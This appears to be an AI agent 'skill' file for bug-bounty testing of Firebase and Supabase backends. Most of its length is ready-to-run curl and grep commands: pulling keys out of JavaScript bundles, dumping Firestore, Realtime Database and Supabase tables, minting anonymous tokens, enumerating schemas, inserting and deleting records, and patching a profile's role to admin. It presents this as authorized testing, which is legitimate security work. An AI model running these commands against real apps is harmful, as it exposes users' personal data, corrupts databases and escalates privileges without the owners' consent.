---
name: bb-firebase-supabase
description: "BaaS: open Firebase rules, storage buckets, Supabase RLS gaps, keys."
---

# Firebase & Supabase (BaaS) Security — Bug Bounty Skill

## Overview

Backend-as-a-service platforms put the database behind a public HTTP API and enforce access with
**client-authored rules** — Firestore Security Rules, Realtime Database Rules, or Supabase Row Level
Security (RLS). The API key or anon key is **required in the client**, so it is always found in the
JavaScript bundle; the only thing standing between an attacker and the whole database is whether those
rules were configured.

They frequently are not. This is one of the largest sources of mass data exposure in modern web apps,
because a single missing rule exposes every row: a delivery platform with 204K WhatsApp conversations and
173K phone numbers, a visa-processing platform with 64K users, a fitness chain with 39K users across five
Firebase projects, a dental-booking service with 1,749 leads. All from client-embedded keys and absent
rules.

**The reframing that generates the finding:** the key being public is *by design* and not the bug. The bug
is the rules — and the test is whether an unauthenticated (or trivially-authenticated) client can read or
write the data.

## Techniques & Methodology

### 1. Find the keys in the client bundle

Both platforms leak their credentials into front-end JavaScript by design. Download the bundles (and their
source maps) and grep:

```bash
# Firebase API key
grep -rEn 'AIza[0-9A-Za-z_-]{35}' /tmp/*.js

# Firebase config
grep -rEn 'firebaseConfig|firebase.initializeApp|apiKey|authDomain' /tmp/*.js --include="*.js"
grep -rEn 'firebaseio|firestore|firebasestorage|firebaseapp' /tmp/*.js --include="*.js"

# Supabase
grep -rEn 'https://[a-z0-9-]+\.supabase\.co' /tmp/*.js
grep -rEn 'supabaseUrl|SUPABASE_URL|supabaseKey|SUPABASE_ANON_KEY' /tmp/*.js
```

Also check `.env`, `config.js`, and the source maps, which frequently contain the original config:

```bash
curl -sk "https://$TARGET/.env" | grep -i "SUPABASE"
curl -sk "https://$TARGET/config.js" | grep -i supabase
```

Identify by format:

| Platform | Identifier |
|---|---|
| Firebase API key | `AIzaSy` followed by 35 chars |
| Supabase URL | `https://[project-ref].supabase.co` |
| Supabase anon key | a JWT beginning `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...` |

### 2. Firebase — test the rules

**Firestore (REST API):** the direct test for public read:

```bash
PROJECT="<project-id>"; API_KEY="AIzaSy..."
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents?key=$API_KEY"
# permissive rules -> returns all documents
```

**Realtime Database** uses a different path and is frequently left wide open:

```bash
curl -sk "https://$PROJECT.firebaseio.com/.json"
curl -sk "https://$PROJECT.firebaseio.com/.json?print=pretty"
curl -sk "https://$PROJECT.firebaseio.com/users.json"
curl -sk "https://$PROJECT.firebaseio.com/messages.json"
```

**Get an anonymous auth token first** — many rules are written as "authenticated users can read", and the
platform will mint a token for anyone who asks:

```bash
ANON_RESP=$(curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" -d '{"returnSecureToken": true}')
ID_TOKEN=$(echo "$ANON_RESP" | python3 -c "import sys,json; print(json.load(sys.stdin).get('idToken',''))")
```

Then enumerate collections with that token — **`listCollectionIds` maps the whole schema**:

```bash
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents:listCollectionIds?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -X POST -d '{}'
```

**Then test writes**, which is the difference between a disclosure and a critical:

```bash
# write
curl -sk -X POST "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/test_collection?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -H "Content-Type: application/json" \
  -d '{"fields": {"test": {"stringValue": "marker"}}}'
# 200 -> write access confirmed
```

Firebase Storage is a separate ruleset with its own public-listing test:

```bash
curl -sk "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o?key=$API_KEY"
curl -sk "https://storage.googleapis.com/$PROJECT.appspot.com"
```

### 3. Supabase — map the schema through PostgREST

Supabase's REST layer is PostgREST, which **returns table-name hints on a bad table** — the fastest route to
the full schema:

```bash
SUPABASE_URL="https://<ref>.supabase.co"; ANON_KEY="eyJ..."
curl -sk "$SUPABASE_URL/rest/v1/" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
curl -sk "$SUPABASE_URL/rest/v1/?apikey=$ANON_KEY"    # OpenAPI spec, sometimes exposed
```

Then probe conventional table names — a `200` means the RLS policy allows public read:

```bash
for table in users profiles user_profiles customers orders products messages posts \
             comments settings config api_keys tokens sessions accounts transactions \
             documents files uploads; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "$SUPABASE_URL/rest/v1/$table?limit=1" \
    -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY")
  [ "$code" = "200" ] && echo "[+] PUBLIC TABLE: $table"
done
```

PostgREST query syntax gives precise reads — column selection, filtering, and pagination:

```bash
# all columns
curl -sk "$SUPABASE_URL/rest/v1/$TABLE?select=*" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

# high-value columns only
curl -sk "$SUPABASE_URL/rest/v1/$TABLE?select=id,email,username,role" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

# filter (e.g. admins)
curl -sk "$SUPABASE_URL/rest/v1/$TABLE?role=eq.admin&select=id,email" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"

# total row count, from the Content-Range header
curl -sk -I "$SUPABASE_URL/rest/v1/$TABLE?select=*" -H "apikey: $ANON_KEY" | grep -i content-range
```

The `Content-Range` header tells you the **number of exposed rows**, which is what turns "a table is
readable" into "64,000 user records are exposed" in the report.

### 4. Test writes explicitly

A readable table is disclosure; a writable one is data integrity loss. Test both:

```bash
# Supabase insert
curl -sk -X POST "$SUPABASE_URL/rest/v1/$TABLE" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" \
  -H "Content-Type: application/json" -d '{"marker":"test"}'

# Supabase update / delete
curl -sk -X PATCH "$SUPABASE_URL/rest/v1/$TABLE?id=eq.<ID>" -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $ANON_KEY" -H "Content-Type: application/json" -d '{"role":"admin"}'
curl -sk -X DELETE "$SUPABASE_URL/rest/v1/$TABLE?id=eq.<ID>" -H "apikey: $ANON_KEY"
```

**Then look for privilege escalation** — the RLS policies are often permissive enough to update your own
`role`:

```bash
curl -sk -X PATCH "$SUPABASE_URL/rest/v1/profiles?id=eq.$MY_ID" -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $ANON_KEY" -H "Content-Type: application/json" \
  -d '{"role":"admin"}'
```

### 5. Test the auth surface

- **Sign up anonymously** where enabled — it may grant read access to "authenticated" rules.
- **Sign up with an arbitrary email** where email confirmation is disabled.
- **Check the user-metadata trust**: a Supabase signup accepts a `data` object that populates
  `user_metadata` in the JWT. If the app or its RLS policies read a role from there, it is
  privilege escalation at signup (see [auth_bypass.md](auth_bypass.md)).
- **Storage buckets** are a separate ruleset from the database — test listing and upload there too.

### 6. Check the service-account leak

A Firebase/GCP **service-account JSON** in a client bundle, a repo, or an exposed `.env` is a far worse
finding than a web API key: it bypasses rules entirely. If you find one, treat it as a cloud-credential
compromise, and check what it can reach (see [access_control.md](access_control.md)).

## Payload / Script Library

Key discovery:

```bash
grep -rEn 'AIza[0-9A-Za-z_-]{35}' /tmp/*.js
grep -rEn 'https://[a-z0-9-]+\.supabase\.co' /tmp/*.js
grep -rEn 'supabaseUrl|SUPABASE_URL|supabaseKey|SUPABASE_ANON_KEY' /tmp/*.js
```

Firestore — public read, schema map, write test:

```bash
curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents?key=$API_KEY"

curl -sk "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents:listCollectionIds?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -X POST -d '{}'

curl -sk -X POST "https://firestore.googleapis.com/v1/projects/$PROJECT/databases/(default)/documents/test_collection?key=$API_KEY" \
  -H "Authorization: Bearer $ID_TOKEN" -H "Content-Type: application/json" \
  -d '{"fields": {"test": {"stringValue": "marker"}}}'
```

Anonymous auth token (mints access for "authenticated" rules):

```bash
curl -sk "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" -d '{"returnSecureToken": true}'
```

Realtime Database — read, write, delete:

```bash
curl -sk "https://$PROJECT.firebaseio.com/.json"
curl -sk "https://$PROJECT.firebaseio.com/.json?auth=$ID_TOKEN"
curl -sk -X PUT "https://$PROJECT.firebaseio.com/test.json" -H "Content-Type: application/json" -d '{"marker":true}'
curl -sk -X DELETE "https://$PROJECT.firebaseio.com/test.json"
```

Storage buckets:

```bash
curl -sk "https://firebasestorage.googleapis.com/v0/b/$PROJECT.appspot.com/o?key=$API_KEY"
curl -sk "https://storage.googleapis.com/$PROJECT.appspot.com"
```

Supabase — schema map and read:

```bash
curl -sk "$SUPABASE_URL/rest/v1/" -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
curl -sk "$SUPABASE_URL/rest/v1/$TABLE?select=*&limit=1000&offset=0" \
  -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY"
curl -sk -I "$SUPABASE_URL/rest/v1/$TABLE?select=*" -H "apikey: $ANON_KEY" | grep -i content-range
```

Supabase — write and privilege escalation:

```bash
curl -sk -X POST "$SUPABASE_URL/rest/v1/$TABLE" -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $ANON_KEY" -H "Content-Type: application/json" -d '{"marker":"test"}'

curl -sk -X PATCH "$SUPABASE_URL/rest/v1/profiles?id=eq.$MY_ID" -H "apikey: $ANON_KEY" \
  -H "Authorization: Bearer $ANON_KEY" -H "Content-Type: application/json" -d '{"role":"admin"}'
```

## Tools

- **`curl`** — everything here is plain HTTP; no special client is required.
- **`grep` over the bundle and source maps** — the discovery step. Source maps frequently carry the
  original config and sometimes imported secrets.
- **`jq` / `python3 -m json.tool`** — the responses are JSON; make them readable.
- **`firebase` CLI** — can confirm project configuration where you have any access.
- **PostgREST documentation** — the query syntax (`select`, `eq.`, `limit`, `offset`) is worth knowing
  precisely; it turns a probe into a surgical extraction.
- **A Firebase/Supabase account of your own** — to test the auth paths (anonymous signup, arbitrary email)
  without touching a user's data.

## Testing Checklist

- [ ] Download the JS bundles and source maps; grep for both platform signatures.
- [ ] Check `.env`, `config.js`, and other config paths for the same keys.
- [ ] Identify the platform by key format.
- [ ] Firebase: test Firestore public read via the REST API.
- [ ] Firebase: test Realtime Database `.json` read.
- [ ] Firebase: obtain an anonymous auth token and retry as "authenticated".
- [ ] Firebase: map collections via `listCollectionIds` and `collectionGroup`.
- [ ] Firebase: test write and delete.
- [ ] Firebase: test Storage bucket listing.
- [ ] Supabase: enumerate tables (bootstrap from the error hint, then conventional names).
- [ ] Supabase: read with `select=*`, filter, and read `Content-Range` for the row count.
- [ ] Supabase: test insert, update and delete.
- [ ] Supabase: test updating your own `role`/permission columns.
- [ ] Supabase: test the auth surface (anonymous signup, arbitrary email, `user_metadata` trust).
- [ ] Check for a leaked Firebase/GCP service-account JSON (a rules bypass, not just a key).
- [ ] Quantify the exposure before reporting.

## Notes & Edge Cases

- **The key is meant to be public; the rules are the control.** Do not report the key alone. The finding is
  what the key reaches with no credentials — or with a trivially-obtained anonymous token.
- **"Authenticated" rules are often "anyone who asks".** If anonymous signup is enabled, anyone can mint a
  token and satisfy the rule. Always test the authenticated path, not just the anonymous one.
- **Writes are the escalation.** Read exposure is serious; an insert, update or delete is data integrity
  loss and affects real users. Test both, and report whichever you proved.
- **`Content-Range` is your impact number.** "A table is readable" is weaker than "64,000 rows, including
  emails and phone numbers, are readable". Get the count.
- **Storage is a separate ruleset.** A locked-down database frequently sits beside a wide-open bucket.
- **Service-account JSON is a different class of finding** — it bypasses the rules entirely. Treat it as
  cloud credential compromise.
- **Supabase `user_metadata` is client-supplied at signup.** A role read from there is privilege escalation
  at registration, the same primitive as the identity-metadata injection in the auth file.
- **Stop at the proof.** Reading a whole production database to demonstrate the issue is both a scope risk
  and unnecessary; sample a few rows, record the count, and stop.
- **Report to the right party.** The data belongs to the app owner, not the platform — but the platform's
  own security contact is worth notifying if the exposure is systematic.
